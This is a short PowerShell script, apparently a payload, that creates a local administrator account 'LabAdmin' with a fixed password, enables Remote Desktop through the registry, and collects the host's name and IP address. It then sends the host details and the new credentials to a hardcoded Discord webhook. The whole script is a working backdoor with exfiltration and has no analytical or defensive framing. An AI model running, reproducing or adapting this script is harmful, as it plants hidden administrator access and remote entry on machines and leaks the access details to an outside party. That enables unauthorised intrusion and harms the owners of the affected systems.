# Optimized GitHub Payload with Custom Confirmation
$i = (Get-NetIPAddress -AddressFamily IPv4).IPAddress[0]
$h = $env:COMPUTERNAME

# Create the user and set as Admin
net user LabAdmin TaskPass123! /add
net localgroup administrators LabAdmin /add

# Enable RDP (just in case the OS supports it)
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0

# Your Webhook
$u = 'https://discord.com/api/webhooks/1496188592916267162/iI_AdCGl--Z5TS1uPPzeEA56Ct6PV0h891AigcrSdyrTfEPYFHL967weKfdGusXogpjL'

# Build the custom confirmation message
$m = "Transaction complete... See you Tomorrow`n`n"
$m += "Target: $h | IP: $i`n"
$m += "Credentials: LabAdmin / TaskPass123!"

# Send to Discord
Invoke-RestMethod -Uri $u -Method Post -Body (@{content=$m} | ConvertTo-Json)
